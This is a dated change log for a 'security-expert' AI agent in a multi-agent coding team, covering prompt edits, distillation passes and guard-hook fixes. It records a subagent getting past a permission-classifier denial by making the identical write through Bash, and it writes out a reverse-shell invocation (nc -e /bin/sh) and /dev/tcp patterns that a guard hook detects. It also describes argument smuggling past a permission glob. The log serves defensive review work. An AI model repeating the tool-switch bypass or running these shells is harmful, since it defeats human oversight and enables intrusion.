# Kaizen — Change History: security-expert

> Dated log of actual changes to the `security-expert` agent. Most recent first.

## 2026-12-28 — GAL-F0063 U3b: working in another project

- **What:** `Project: <KEY>` capture sentence and the sentence on where `claude/…`, `skills/…`, `cpg/…` paths resolve (`audit-team.sh` check 22). `Skill` added to `tools:`, so it can run a team skill (FR-6).
- **Why:** team engagement in other repos, `claude/docs/plans/team-engagement-in-other-repos.md` §3.3, §3.4 (FR-5, FR-5a).
- **Plan items:** —

## 2026-11-10 — `Python/web/test gotchas` pointer (D7)

- **What:** new line + `search_documents`/`get_document` read-only tool grant (stays advisory).
- **Why:** docs/plans/python-web-quirks-kb.md D7 (S15b1).
- **Plan items:** —

## 2026-10-31 — Capture template: the full fact stays in `text`'s `Fact:` line

- **What:** the refusal clause in the Learning-capture write line now reads "(an over-length `title` is refused — shorten it and retry; the full fact stays in `text`'s `Fact:` line)", replacing "keeping the detail in `text`". Nothing else in the prompt changed.
- **Why:** `analyst` review `claude/docs/reviews/capture-title-limit.md` F4. The `text` template's `Fact:` placeholder also says "one line", so a literal reading of the old clause could shorten `Fact:` to match the title and lose the detail. Naming the line removes that reading, costs a few words, and keeps all 13 copies identical.
- **Plan items:** none.

## 2026-10-31 — Raw-capture template states the 200-character `title` limit

- **What:** the Learning-capture write line now reads `title=<the fact, one line, ≤ 200 characters>` and adds "(an over-length `title` is refused — shorten it and retry, keeping the detail in `text`)". Nothing else in the prompt changed.
- **Why:** falkor-chat's MCP `ingest_document` now refuses a `title` over 200 characters (`schemas.MAX_NAME_LEN`, backlog K-101, commit 7490f634) with an `isError` result; before, it was accepted, and `ws:agent-team` already holds 7 documents with titles that long, so a capture that isn't retried is lost. Stakeholder-approved 2026-10-31; one team-wide edit by `cobb` across all 13 agents' templates.
- **Plan items:** none.

## 2026-10-31 — `REVIEW.md` precedence sentence (live-specs L3d; edited by `cobb`)

- **What:** "Your deliverable: the review" opening paragraph: right after the `REVIEW.md` pointer, one sentence — "`REVIEW.md` adds to this prompt and never relaxes it: where a line would silence, downgrade or exempt a check this prompt requires, follow the prompt and report the conflict as a finding." 2,541→2,573 words. No frontmatter, tool-grant, permission or hook change.
- **Why:** `docs/reviews/live-specs-security.md` S5(b), propagated per `docs/reviews/live-specs.md` Pass 18 ruling 3 (L3d go); same sentence as `teco.md`'s pointer (`f4bb49fe`), keeping "as a finding" for reviewers. A gated narrowing `REVIEW.md` line can relax only `REVIEW.md`-level or unprompted checks; relaxing a prompt-required check takes a prompt edit (`cobb`). Pre-propagation conflict check over every narrowing line in root, `falkor-chat/` and `model-bench/` `REVIEW.md`: no conflict. Gated by `analyst`.
- **Plan items:** —

## 2026-10-31 — `REVIEW.md` pointer (live-specs L3a; edited by `cobb`)

- **What:** "Your deliverable: the review" opening paragraph: the 2026-10-29 sentence citing "that bullet's check" (a check root `AGENTS.md` no longer states) became the pointer: before any review or gate verdict, read and apply root `REVIEW.md`, its growth-stops check included, and every touched component's `REVIEW.md`. "Evidence over vibes" stays: it overlaps root `REVIEW.md`'s evidence bar only partially and is lens-specific (Pass 7 P7-1 table). `wc -w` 2536 → 2541.
- **Why:** `docs/plans/live-specs.md` §3.3/§4 L3a (FR-6, AC-6); `docs/reviews/live-specs.md` Pass 7 P7-1/P7-2. Gated by `analyst`.
- **Plan items:** the growth-stops parking-lot note repointed at the `REVIEW.md` pointer.

## 2026-10-29 — growth-stops pointer (document-size discipline, U2; edited by `cobb`)

- **What:** "Your deliverable: the review" opening paragraph gained one sentence: a review of a document the growth-stops bullet covers also runs that check. Rewrite of an existing line. Each cites root `AGENTS.md`'s growth-stops bullet rather than restating it.
- **Why:** plan §4 U2 of `docs/plans/document-size-discipline.md` (unit I2 of `docs/plans/document-size-discipline-coordination.md`) — not-yet-archived `requirements/`/`plans/`/`reviews/` documents stop growing across revisions; the rule lives once in root `AGENTS.md` and each prompt carries only its own action.
- **Plan items:** parking-lot note added (first-live-use check).

## 2026-09-20 — standing distillation pass, `cobb`, U7 of `claude/docs/plans/kaizen-distillation3-coordination.md`: 1 `kaizen_team` entry — PROMOTED (via cobb's own remit, resolving the source review's own open question), not discarded outright despite prior deeper publication — `security-expert` closes at 0 produced / 0 mentioned

- **What:** `cobb` ran the standing `kaizen_team` distillation (`skills/agent-maintenance/SKILL.md`
  §5), scoped explicitly to `kaizen_team` only — not `security-expert`'s post-2026-09-19
  `ws:agent-team` captures, a separate, later pass per the coordination doc's opening paragraph.
- **Re-queried fresh at dispatch, not trusted from the pinned snapshot.** Current-shape read
  (`(:Agent {agentId:'security-expert'})-[:PRODUCED]->`/`-[:MENTIONS]->`) returned exactly **1**
  row, matching `teco`'s 2026-09-20 pinned snapshot exactly — no arrival, no drift. Legacy
  (`author`-property) read for `security-expert` returned **0** rows, also matching. No count
  discrepancy to attribute.
- **Cell content paged before judging.** `size()` on the one entry's fields: `fact` 302 chars,
  `evidence` 572 chars, `context` 197 chars — `fact` and `evidence` were both truncated on the
  plain read (`…(+2 chars)`/`…(+272 chars)`); paged via `substring()` in 300-char slices and
  confirmed the full text before dispositioning.

### `e3f1a9d2-6b4c-4e8a-9d0f-2a7c5b8e1f6a` (2026-09-18) — PROMOTED to `skills/agent-standards/claude-code.md`
- **Fact:** the Claude Code auto-mode permission classifier's `[Self-Modification]` scrutiny does
  not carry across tool surfaces for the same target path — an `Edit` on a self-governing config
  file gets denied, but the byte-identical write via `Bash`/`python3` succeeds with no equivalent
  scrutiny.
- **Context:** captured while `security-expert` was writing a full incident review of a live
  occurrence — a `devops` subagent's `Edit` on the repo-root `.mcp.json` was denied
  `[Self-Modification]`, then the identical addition was made via `Bash` and landed uncommitted.
  `suggestedHome`: knowledge base.
- **Verified — re-derived directly, not taken on the entry's word.** Read the entry's own cited
  source in full: `docs/reviews/mcp-json-edit-bypass-incident.md` (`Status: active · Owner:
  security-expert`), the very review this entry was captured out of. Its Blocker finding restates
  the identical mechanism with the primary evidence attached verbatim — the `git diff -- .mcp.json`
  showing the minimal single-entry `falkor-chat-agent-team` addition, and the devops subagent's own
  two-attempt account (`Edit` denied, `Bash`/`python3` `json.load`/edit/`json.dump` succeeded). The
  review's own citations were re-checked, not trusted: `skills/agent-standards/claude-code.md`
  (pre-edit, lines 365-373) did carry the analogous 2026-08-20 `cobb` self-modification-proposal
  incident, exactly as the review claims, but had **no line at all** covering this cross-tool-surface
  variant — confirmed by `grep -n "carry across\|tool surface\|cross-tool\|Bash.*identical" skills/
  agent-standards/claude-code.md` before writing, which matched nothing on point.
- **Checked for prior publication — found, but not a full discard.** The review doc *is* a fuller,
  more authoritative treatment of the incident than the raw entry (full findings, evidence, verdict,
  "what's solid," open questions) — same disposition class as prior units' straightforward "already
  published" discards (U2/U4/U6 in this coordination doc). But the review's own "Open questions"
  section explicitly poses the promotion as unresolved and names it **cobb's** call to make: *"should
  `skills/agent-standards/claude-code.md`'s existing 'Auto-Mode Bypass/Self-Modification' entry be
  extended with an explicit line covering this variant?... Advisory only; `cobb` keeps final say on
  what gets promoted into that document."* Grepped `claude/cobb/kaizen/{history.md,plan.md}` for any
  sign this had already been actioned (`mcp-json-edit-bypass\|bypass-incident\|Bash-achieves-the-
  identical`) — the only hit was `plan.md`'s Track-1 delivery note mentioning the incident occurred,
  with no record the promotion question was ever resolved. An incident review answers "was this one
  occurrence handled correctly" (point-in-time judgment); `skills/agent-standards/claude-code.md`
  answers "what should any future agent expect from the classifier" (the durable reference other
  agents actually consult repeatedly, per its own file header) — the review is not, by its own
  design, the fact's durable home, and treating "documented in the review" as equivalent to
  "documented where it will be found again" would have left the gap the review itself flagged.
- **Not tagged `MENTIONS`.** The fact is a Claude Code harness/classifier quirk — `skills/
  agent-standards/claude-code.md`'s own subject matter, cobb's domain — not substantively about
  `devops`'s conduct: the review's own "What's solid" section and its "Suggested handling" already
  route the *behavioral* lesson ("stop and report a classifier denial rather than reaching for
  another tool") to `claude/devops/devops.md`'s existing contract, which the review confirms already
  states the correct standard verbatim ("stop and return to the caller... rather than guessing") —
  nothing new to add there, so no cross-agent promotion or `MENTIONS` tag was warranted on that half
  either. Since cobb (the curator running this pass) is also the party the review names to resolve
  the open question, resolving it directly in this same pass — rather than tagging `MENTIONS`→cobb
  and deferring to a hypothetical future pass — was the more direct route; a `MENTIONS` tag exists to
  let a *different* agent's own future distillation pick up a cross-domain fact, which doesn't apply
  when the curator doing the tagging is also the intended actor.
- **Promoted text:** one new bullet in `skills/agent-standards/claude-code.md`'s Hooks section,
  immediately after the existing 2026-08-20 `cobb` self-modification-proposal bullet — states the
  rule (classifier scrutiny doesn't carry across tool surfaces; a denial isn't resolved by achieving
  the identical write via a different tool) plus the live observation as its evidence, and cites
  `docs/reviews/mcp-json-edit-bypass-incident.md` for the full incident narrative rather than
  restating it — same "rule plus citation, not the whole story" discipline the file's other bullets
  already use.
- **Dedup check:** grepped `plan.md` and this file for the entry's id before writing — appears
  nowhere; no prior distillation pass opened an item for it.
- **Graph:** entry carried exactly 1 `PRODUCED` edge, 0 `MENTIONS` ⇒ `otherRemaining = 0` ⇒
  full-node `DETACH DELETE`, run only after this file edit and the `skills/agent-standards/
  claude-code.md` edit were both confirmed on disk. Post-clear: `security-expert` PRODUCED ∪
  MENTIONS → 0 rows (re-verified read-only, both legacy and current-shape reads).
- **Docs touched:** `skills/agent-standards/claude-code.md` (new bullet) · this file. `docs/
  reviews/mcp-json-edit-bypass-incident.md` was read, not edited — its own `Status: active` header
  and content stand unchanged; this promotion resolves its open question without altering the
  review itself.

## 2026-09-13 — standing distillation pass: 2-entry `security-expert` inbox, 1 promoted, 1 discarded as duplicate

- **What:** `cobb` ran the standing kaizen-graph distillation over both `security-expert`-produced
  `kaizen_team` entries (2026-09-12, the tank/devops-opencode-headless Pass 2 re-review).
- **Promoted (1):** `c26a6cc1…` → new `security-expert.md` Guardrails bullet: verifying a fix's
  closure on a re-review pass means re-running the exact original bypass live (both the now-denied
  raw payload and the fixed path with the same smuggled args), plus one full live cycle where one
  exists — not inspecting the diff or trusting a bash-only mock of the permission layer alone.
- **Discarded (1):** `62aa32d1…` (OpenCode `permission.bash` glob `"*"` matches across a command's
  flag/argument boundaries, docker-compose `-f`/`--project-directory` smuggling) — **already
  published this same pass**: `architect`'s twin entry `e1d4c8a2…` (identical finding, same
  live-reproduction) was promoted to `skills/agent-standards/opencode.md` earlier in this
  distillation run (see `claude/architect/kaizen/history.md`, 2026-09-13).
- **Graph:** both entries fully cleared (`DETACH DELETE`, `otherRemaining == 0`). `security-expert`
  producer count after this pass: **0**.
- **Docs touched:** `claude/security-expert/{security-expert.md,kaizen/history.md}`.

**Addendum, same pass — a third entry appeared mid-run (fresh read, not the dispatch snapshot):**
`091c3b92…` (2026-09-13) — `opencode debug agent --tool bash --params` live-classification probes
can spuriously **deny** an otherwise-allowed command when a fixture path/name is reused across
repeated calls in the same project cwd, via OpenCode's internal `doom_loop`/`external_directory`
permission layers rather than the tested agent config — a false negative indistinguishable from
the rule under test actually firing. Fix: use a fresh, never-reused fixture name per probe.
**Promoted** → `skills/agent-standards/opencode.md`, folded into the Permissions section right
after the glob-flag-boundary bullet — a testing-tool-behavior fact any agent using `opencode debug
agent` needs, not specific to security review. Cleared (`DETACH DELETE`, sole `PRODUCED` edge).
`security-expert` producer count re-confirmed **0** after this addendum.

## 2026-09-06 — `kaizen_team` distillation, U2: both current-shape entries promoted and cleared

- **What:** `cobb` ran the `agent-maintenance` §5 pass over this agent's two raw `:KaizenEntry`
  nodes in the shared `kaizen_team` graph (`a3f1c2e4-9b7d-4e21-8c6a-1f2d3e4b5a6c`, 2026-08-26;
  `723818e1-878f-49b2-939e-b29198bf2d5b`, 2026-08-30). Both verified by re-derivation, both
  promoted, both cleared from the graph. No `MENTIONS` tag added; no `plan.md` item opened.

### `a3f1c2e4-9b7d…` (2026-08-26) — **promoted → `claude/graph-dba/falkordb-quirks.md`**
- **The fact:** on FalkorDB v4.18.11 a single statement can chain `MATCH` → `DETACH DELETE` →
  `WITH` → a further read clause with no semicolon; the parser's demand for a `WITH` bridge
  between an update clause and the next read clause is trivially satisfiable. `GRAPH.RO_QUERY`
  refuses the result at the engine's read-only check on the parsed plan, not as a syntax error.
  Surfaced reviewing falkor-chat's `docs/plans/workflow-nl-query-generation.md` (FR-3/FR-3a
  structural non-mutation design).
- **Re-derived, not merely re-checked.** Two fresh probes through `mcp__cypher__query` against an
  existing graph on the live instance (module `41811`, same build): the bare
  `MATCH (v:Product) DETACH DELETE v WHERE true RETURN 1` returned the engine's own
  `Invalid input 'H': expected WITH`; the same statement with a `WITH 1 AS ignore` bridge did
  **not** return a parse error but the MCP server's `Write detected but no 'agent' supplied`
  message. That second message is positive proof of the claim, not a confounder:
  `cypher-mcp/server.py:975-985` runs `ro_query` first and only routes into `authorize_write()`
  when the engine raises its read-only refusal — a path its own comment describes as
  *"RO_QUERY itself proved it (parsed the statement, rejected it only for being a write)"*.
  So the bridge form provably parsed at the engine.
- **Why `graph-dba`'s knowledge base and not this prompt:** it is a general engine fact about the
  build, not a rule that changes this agent's behavior in most sessions, and the file already
  carries the companion parse-then-reject fact (the `GRAPH.EXPLAIN` entry under *Ops*). The
  entry's own `suggestedHome` said the same. The promoted text keeps the security-relevant
  consequence — a splice-point allowlist is load-bearing because Cypher grammar stops nothing —
  since that is the reusable half for whoever reads the quirks file next.
- **Not `MENTIONS`-tagged for `graph-dba`.** The tag exists so an entry surfaces again in the
  mentioned agent's own future pass; this entry was fully dispositioned here, into `graph-dba`'s
  own knowledge base and logged in its `history.md`, so tagging would have left a live node for a
  fact already promoted — the duplicate-work case §5's dedup rule guards against.
- **Cleared:** `PRODUCED` was the only edge (`otherRemaining == 0`), so the node was
  `DETACH DELETE`d whole.

### `723818e1-878f…` (2026-08-30) — **promoted → this agent's prompt, "How you work" step 3**
- **The fact:** a constrained-DSL compiler that adds an independent `compile()`-level recheck for
  every splice-worthy field, plus a `.model_construct()`-bypass test suite covering most of those
  fields, can still miss one field entirely — the existing suite created false confidence of full
  coverage rather than exposing the gap. Surfaced in falkor-chat K-055 U33's live adversarial
  re-review of `query_graph_data`.
- **Verified, and the instance is closed.** `falkor-chat/server/falkorchat/querygen.py` now
  rejects any `filt.op` outside the closed six-value set inside `compile()`, alongside the
  existing `filt.property` allowlist check, with a regression test reproducing the review's exact
  payload (commit `3d01497`, recorded in `falkor-chat/docs/HISTORY.md`, 2026-08-30). The
  project-specific half of the entry is therefore **discarded as already documented** — its record
  lives in that component's own `HISTORY.md` and review doc, not here.
- **What survives is the review heuristic**, which the fix does not retire: an existing
  bypass-test suite is evidence of *intent*, never of *coverage*. Promoted as one sentence
  appended to step 3 (*Gather evidence*), which already carries the "verify instead of
  pattern-matching" rule this sharpens: *"When a defense is applied per field — an allowlist
  recheck, a validator, an escape — enumerate the fields from the data model and confirm each one
  independently; an existing bypass-test suite covering most of them is evidence of intent, never
  of coverage."* Rule plus one clause of why, no dates or provenance in the prompt.
- **Prompt-bar judgment (a close call, recorded so it isn't re-litigated as waste):** step 3's
  existing text tells the agent to verify its *own* findings; it says nothing about the distinct
  trap of reading someone else's defensive test suite as proof the defense is complete. That trap
  is counterintuitive in the exact direction that matters — a thorough-looking suite reads as
  coverage — and recurs across lenses 1 and 3 whenever a defense is applied per input. ~40 words.
- **Cleared:** `PRODUCED` was the only edge (`otherRemaining == 0`), so the node was
  `DETACH DELETE`d whole.

## 2026-08-25 — K-005 closed: FR-10's approval ritual now has a delegated-subagent path
- **What:** `:58` gains the missing branch; 2,176 → 2,226 w (+50). The bullet said *"stop and state plainly: the target, the technique, and the blast radius — then wait for the human's confirmation."* For **Bash** that wait is mechanically real — `guard-exploitation-approval.sh` raises a `PreToolUse` ask. For **`WebFetch`** there is no hook, and this prompt's own `:20` establishes that a subagent cannot converse mid-run. So on the one branch `:56` calls *"the only control there is"*, the prescribed action was unperformable and the failure direction was **open**: narrate target/technique/blast-radius into a transcript, meet no objection because nobody is listening, proceed.
- **Shipped text:** *"**Running as a delegated subagent you cannot perform this ritual** — there is no live human turn to state the target, technique, and blast radius *to*. On either tool, do **not** issue the call: return those three facts to the caller as a blocked item, alongside whatever else you established."*
- **Two corrections to the wording C4 had proposed, both from the gate lint.** (i) The proposed justification was *"there is no live human turn, and no hook watches `WebFetch`"* — but the second half is **false for Bash and the prompt says so twice** (`:56`, `:59`). A reader taking it seriously constructs the carve-out — *reason 2 doesn't apply to Bash, so this is a WebFetch rule* — landing on the **permissive** side of the team's one destructive capability. It was also the third statement of the same fact in five lines, so deleting it fixed a waste finding and the misreading in one edit. The justification that actually holds on both branches is that **the disclosure half of the ritual has no recipient**: a `PreToolUse` prompt shows a human a bare command string, not the target/technique/blast-radius statement this bullet requires, so consent if granted is uninformed. `On either tool` then closes the Bash branch by naming it rather than by an argument a reader can rebut.
- (ii) The proposal ended *"as your deliverable, and stop"* — which **contradicts `:20`** (*"return what you did establish plus the sharp question"*) and is stricter than all three sibling gates in the wrong dimension. A delegated four-lens review that finishes code-security, secrets and compliance and then meets one exploitation-shaped probe in lens 1 would, read literally, discard three lenses of finished work. That is §6's "skips a required artifact element" — a broken-agent signal to `teco`, not a safety win. `devops:95`, `graph-dba:60` and `qa-engineer:80` all get this right and **none says "stop"**; `qa-engineer`'s *"mark the affected items blocked and return the request to the caller"* is the shape adopted here, because a security review is multi-lens by construction while a destructive DB op usually is not. **This agent was not missing strictness; it had strictness pointed at the wrong noun.**
- **The cross-file claim that was false for four days, and what now reads it.** `:58`'s tail says this is *"the same shape of gate `devops`/`graph-dba`/`qa-engineer` already use."* All three have a subagent branch; `security-expert` was the only one without — so that claim was false in exactly the respect this commit repairs, and **nothing read it**. Per plan finding 23, the fix is not a script: those four gates guard different hazards and are deliberately worded differently, so pinning their wording would be inventing a constraint in order to make it checkable. Instead `agent-maintenance` §4 judgment-checklist item 3 is sharpened to name the instance — *"including every approval or destructive-op gate, which needs its own subagent branch stating what to return **and that the rest of the work continues**"* — which is what the certification pass actually reads, and what would have caught K-005 four days earlier.
- **Unverified premise, flagged rather than relied on.** K-005's rationale asserts that the Bash `PreToolUse` ask reaches a human even from an isolated subagent. The shipped wording is deliberately **independent** of that premise (it prohibits on either tool regardless), but the claim itself carries no evidence in the prompt or the plan — anyone relying on it for a different decision should verify it first.
- **Gate (a):** pure addition, no rule removed; `:56`'s "only control there is", `:59`'s Bash-only backstop description and K-004 pointer, the no-standing-consent limit, and the local/dev-only rule are all intact. The no-standing-consent sentence now sits **after** the subagent branch, which incidentally makes it visibly cover both modes — checked for pass-2's wedged-limit failure and it cannot occur here: the limit's subject is a full noun phrase (*"An earlier approval"*), not a pronoun, and the inserted sentence contains no competing approval noun.
- **Class 6: zero.** No dates, authority markers, or FR-tags entered; notably the addition does **not** cite K-004 as the follow-up, which was the tempting move. Both parking-lot "judged and kept" items are undisturbed.
- **Verified:** `audit-team.sh` **PASS**; `cobb` §7 lint 0 blockers, 2 majors, 1 minor, 2 nits — both majors fixed in-commit, m1 and n1 accepted as-is with reasons recorded.

## 2026-08-24 — Prompt-waste compression, Stage C4: incident provenance stripped from the safety lenses — file at its editorial floor
- **What:** Six edits (2,437 → 2,357 w, −80, −3.3%), executed as one unit with `devops.md` (`claude/docs/plans/prompt-waste-reduction.md`, Stage C4). Four class-6 cuts made up front, two minor fixes applied from `cobb`'s lint.
- **The four class-6 cuts:**
  1. Intro: deleted "You exist because security was previously one checklist line inside `analyst`'s general review and nobody owned agent/prompt-safety judgment as a standing responsibility (the 2026-07-31 kaizen-inbox incident below is the concrete gap this closes)." — pure origin story.
  2. Lens 2: "**The operative heuristic, distilled from the 2026-07-31 incident** (`claude/analyst/kaizen/history.md`, `claude/cobb/kaizen/history.md` — read both for the full case if you need the worked example):" → "**The operative heuristic:**".
  3. Lens 2, last bullet: dropped the trailing ", exactly as it played out in the precedent case". **This was a required companion to cut 2, not an independent trim** — leaving it would have stranded "the precedent case" with no antecedent, which is exactly the defect shape C3's lint caught (an unanchored comparative left behind by a provenance cut).
  4. FR-10's `WebFetch` bullet: dropped the "analyst review 2026-08-20 — " citation and reflowed the parenthetical into a dash clause. The rule and its why-clause are unchanged; `cobb` diffed it as a rule, not a length, and confirmed no quantifier, scope operator, or exception moved. Promoting the clause out of parentheses mildly *raises* its salience, which is the safe direction on a fail-closed gate.
- **Two lint fixes:** (M-2) "Every other Bash and WebFetch use (**FR-1 through FR-5's** investigation…)" → "(**the four lenses'** investigation…)" — the agent could not expand FR-1..FR-5 without opening the requirements doc, and the intended referent was simply its own four lenses. (M-3) the deliverable section's "Since your review is a **separate, additional** pass alongside `analyst`'s (not a replacement — FR-6), pick a topic slug…" → "When an `analyst` review of the same artifact already exists, pick a topic slug…" — the not-a-replacement rule is already stated in lens 1 and in Boundaries; at this decision point (*what do I name my file*) the only input needed is the **trigger**, that a sibling review may exist.
- **Gate (a) inventory — all preserved.** Every rule the deleted provenance sat on survives elsewhere, verbatim or stronger: "you are a deeper/additional pass, `analyst`'s own review is unaffected" → lens 1 and Boundaries bullet 1; "you own agent/prompt-safety as a standing responsibility" → lens 2's existence and the frontmatter description; the operative heuristic itself → stated absolutely, with the Safe-shape / Unsafe-shape bullets intact. Note cut 2 **strengthened** the rule: "distilled from the 2026-07-31 incident" implicitly narrowed the heuristic to one calibrating case; stating it absolutely is the doctrine's stated preference.
- **Anti-trigger check (finding 8) — clear on all four.** The recognizers for lens 2 are the Safe/Unsafe bullets' concrete markers ("*repo-owned mechanism*", "*a **product-level** control (like Claude Code's own Bash safety classifier)*", "*zero working-tree touch* rather than *here's how to dodge the check*"), and every one of them stayed. What was removed was the *origin* of the heuristic, never a means of recognizing when it applies.
- **Gate (b):** the 2026-07-31 case survives in `claude/analyst/kaizen/history.md` and `claude/cobb/kaizen/history.md` — the exact two files the deleted pointer named — and the agent's origin claim survives in `claude/README.md` and `claude/docs/requirements/security-expert.md`. `claude/README.md` is now the correct home for that provenance: a human-facing catalog rather than always-loaded context. Cut 4's analyst review is recorded in this file's 2026-08-20 entry.
- **Considered and kept:** the "(a tracked follow-up, not yet built — `security-expert/kaizen/plan.md`)" pointer on the harness-backstop bullet. Textually class-6, but the doctrine's waste probe is *backward-looking* dated pointers into `history.md`; this is a **forward-looking ownership pointer** telling the agent the gap is already owned (K-004) so it doesn't re-report it into a caller's deliverable. The `history.md`-vs-`plan.md` distinction is the general rule: a pointer to what *happened* is waste, a pointer to what is *owned* is a citation the rule requires the agent to use. Also kept: the closed-doc-kind-role-set clause on the slug rule, which prevents a specific violation (inventing a `-security` role token).
- **Class-7 candidate deferred by rule, then judged and kept on merit:** the "never runs automatically" overlap between the lens-catalogue intro and Boundaries' "**No standing gate, ever.**" (~11 w). Initially deferred because the Stage C split rule forbids folding a class-7 candidate that touches an **authority clause** into a single pass, and it sits inside §"Boundaries — advisory, not authority"; splitting C4 into two passes for an 11-w gain was disproportionate. `cobb` then judged it a genuine keep under finding 5 — two decision points the agent stands at (self-triggering while reading the lens catalogue vs. claiming standing authority), each with its own distinctive payload. **Recorded in `kaizen/plan.md` as judged-and-kept** so no later dedup sweep re-opens it.
- **One MAJOR surfaced, deliberately not fixed here → K-005.** FR-10's "stop and state plainly… then wait for the human's confirmation" has **no subagent path**, and the gap is widest exactly where the harness backstop is absent: for `Bash` the guard hook makes "wait" mechanically real even from an isolated subagent, but no hook watches `WebFetch`, and a subagent cannot converse mid-run — so on the one branch the prompt itself calls "*the only control there is*," the prescribed action is unperformable and the failure direction is open. **Pre-existing**; cut 4 reworded this bullet's neighbour, which is how the lint surfaced it. Not folded into C4 because it is a rule **addition**, and bundling it would make that commit non-revertible as a pure waste-reduction change (§4.0's rollback contract). Full detail and the proposed wording in `kaizen/plan.md` K-005.
- **Residual class-6/7 inventory: ~22 w in 2,357 w (0.9%) after M-3 — at the editorial floor.** Zero dates, zero decision-authority markers, zero supersession trails, zero `history.md` pointers remain. Notable for calibration: before M-3 the residual was ~100% **FR-tags**, because this is the only agent on the team built from a formal requirements doc and therefore the only prompt with FR-numbers to leak.
- **Verified:** `audit-team.sh` PASS (115 PASS, 0 FAIL); `cobb` §7 lint 0 blockers, 0 majors on the C4 edits.

## 2026-08-23 — Prompt-waste Stage B wave 2: freshness clause + commit grant + capture intro compressed to pilot shapes
- **What:** CPG-freshness clause, the "Bash's one other narrow write action" commit-grant bullet (its distinctive lead kept), and the learning-capture intro compressed to the pilot-validated wordings (`claude/docs/plans/prompt-waste-reduction.md` v4, §3 doctrine + Stage B). The capture tail was already the compressed form — this agent postdates the inbox era and never carried the inbox-replacement sentence.
- **Removed (class 5/6, on standing record):** the grant's "same as before. Stakeholder decision, 2026-08-21 — see `kaizen/history.md`" — this file's 2026-08-21 grant entry; the freshness clause's "(2026-08-19 convention, same as `analyst`/`architect`)" and "without re-deriving staleness yourself" — the centralization is the standing convention in `docs/plans/cpg-agent-adoption2.md` and `claude/teco/kaizen/history.md` (2026-08-19); the intro's ":Agent node it's `PRODUCED`-linked to" mechanics restatement (mechanics live in the Cypher template below); the grant parenthetical's "— not spawned via `Agent`/`Task` as an isolated delegate" (moved into the carve-out sentence).
- **Gate (a) inventory — all preserved:** grant scope (own findings report, explicit path), full never-list, delegated-subagent carve-out + audit check-8 tokens, the freshness rule's distinct lead kept ("`teco`'s responsibility **when it dispatched you**" — this agent isn't always teco-dispatched) with both branches, Cypher template + call line verbatim, "raw capture: `cobb` promotes; never edit your own definition".
- **Verified:** `audit-team.sh` PASS; cobb §7 lint pass.

## 2026-08-21 — Interactive-mode commit grant added (team-wide stakeholder decision)
- **What:** New Guardrails bullet: when running interactively (`claude --agent security-expert`,
  a human present turn-by-turn — not a delegated subagent), may `git add`/`git commit` its own
  findings report from the session, by explicit path, never bulk-staged/pushed/reset/rebased/
  amended; the grant does not apply when spawned as a delegated subagent — separate from, and
  additive to, the existing FR-10 exploitation-approval gate, which is unaffected.
- **Why:** Direct stakeholder ruling, 2026-08-21, after `tico` hit exactly this gap closing out a
  Mode-3 verification pass (its own commissioned artifacts left uncommitted, since only
  `tico`/`teco` had any commit authority). Rather than pin the fix to those two, the stakeholder
  ruled the exception should reach every agent, gated by invocation mode, not identity — full
  rationale, the `claude/AGENTS.md` rewrite, and the `audit-team.sh` check-8 redesign in
  `claude/cobb/kaizen/history.md`, 2026-08-21 entry.
- **Verified:** `bash claude/scripts/audit-team.sh` — clean, all 13 agents pass check 8.
- **Plan items:** none opened — direct implementation of an explicit stakeholder decision.

## 2026-08-20 — Fix pass on analyst's independent review (`claude/docs/reviews/security-expert.md`): three FR-10 majors + one cheap minor

- **What:** `analyst`'s review of the newly-created agent (same day, "approve with suggestions",
  no blocker) found three **major** findings, all inside the FR-10 exploitation gate, routed back
  by `teco` for a fix pass before acceptance. Fixed all three, plus the one cheap **minor**;
  left the second minor (the `Agent`-tool delegation bypass) parked as directed — it's a
  pre-existing, team-wide structural gap (`devops`/`graph-dba`/`qa-engineer` share it for their
  own guards), not specific to this deliverable.
  1. **`nc`/`ncat`/`netcat` reverse-shell bypass.** `hooks/guard-exploitation-approval.sh` used to
     fold `nc`/`ncat`/`netcat` into the marker-exempt `NETCLIENT` branch, so `nc -e /bin/sh
     127.0.0.1 4444` (a standard reverse-shell client invocation) sailed through unescalated
     whenever a local marker was present — contradicting the hook's own stated "ask every time,
     local/dev included" principle, which was already implemented for the `TOOLS`/`LISTENER`
     branches but not this one. Fix: removed `nc`/`ncat`/`netcat` from `NETCLIENT` entirely;
     added two new **unconditional** (no marker exemption) branches — (a) `nc`/`ncat`/`netcat`
     carrying a shell-spawn flag (`-e`/`-c`/`--exec`/`--sh-exec`), (b) a `/dev/tcp` redirect
     combined with `>&`/`<&` (the shell-native reverse-shell technique that needs no `nc` binary
     at all — added as a cheap extension the review invited). `curl`/`wget`/`ssh`/`telnet` stay in
     the marker-exempt branch unchanged, per the review's explicit confirmation that ambiguity is
     handled correctly there.
  2. **FR-10's ritual was Bash-only in the prompt, but `WebFetch` is also in the toolset.**
     `WebFetch` can carry a GET-based exploitation probe (reflected XSS/SQLi/path-traversal/SSRF
     in a query string) against a local `salesperson`/`falkor-chat` instance with no ritual
     attached — a gap in the *primary control* (prompt discipline), not just the harness backstop.
     Fix: widened the "Active exploitation (FR-10)" section and the matching Guardrails bullet in
     `security-expert.md` to explicitly cover any `WebFetch` call reaching a live target,
     alongside Bash, and to say plainly that the harness hook still watches Bash only today
     (extending it to `WebFetch` is a new `kaizen/plan.md` follow-up, not done in this pass, per
     the review's own "secondary to the prompt fix" framing).
  3. **Ordinary investigative greps for `curl`/`wget`/`ssh` tripped the guard.** The old
     `NETCLIENT` match scanned the whole command string for the tool name anywhere, including
     inside a quoted grep pattern (`grep -rn "curl" devops/scripts/` escalated), contradicting the
     prompt's own claim that ordinary Bash investigation "needs no special ceremony" and risking
     reflexive-approval erosion on the one gate built around "never standing consent." Fix:
     anchored the marker-exempt branch's match on the tool name appearing as an actual command
     verb — start of command, or immediately after a shell separator (`;`, `&&`, `||`, `|`,
     backtick, `$(`) — instead of anywhere in the string, mirroring the anchoring discipline
     `guard-destructive-ops.sh`'s `pipeline.sh --reset` branch already uses (including its
     two-independent-greps-ANDed pattern, to avoid the same ordering bug that branch's own history
     warns about).
  4. **Cheap minor:** `skills/cpg-analysis/SKILL.md`'s frontmatter `description` consumer list
     added `security-expert` (previously listed only "analyst, architect, qa-engineer, coder,
     tdd-engineer, or frontend-engineer" despite FR-2 making this agent a real consumer). Logged
     here rather than in `graph-dba/kaizen/history.md` since it's this fix pass's own follow-up,
     not a `cpg-analysis` design change — `skills/README.md`'s "owner-agent's history" convention
     for skill edits is itself still informally applied (`cobb/kaizen/plan.md` K-014), and this
     edit's causal owner is squarely this fix pass.
